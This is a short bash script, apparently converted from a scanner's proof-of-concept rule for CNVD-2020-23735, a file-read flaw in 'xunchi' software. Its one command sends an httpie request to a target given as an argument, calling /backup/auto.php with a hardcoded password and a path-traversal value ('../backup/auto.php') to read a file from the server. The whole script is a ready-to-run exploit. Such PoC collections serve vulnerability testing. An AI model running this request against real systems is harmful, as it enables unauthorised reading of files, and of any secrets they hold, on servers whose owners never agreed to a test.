#!/bin/bash
# Converted from pocs\xunchi-cnvd-2020-23735-file-read.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/backup/auto.php?password=NzbwpQSdbY06Dngnoteo2wdgiekm7j4N&path=../backup/auto.php" "Accept-Encoding:deflate"
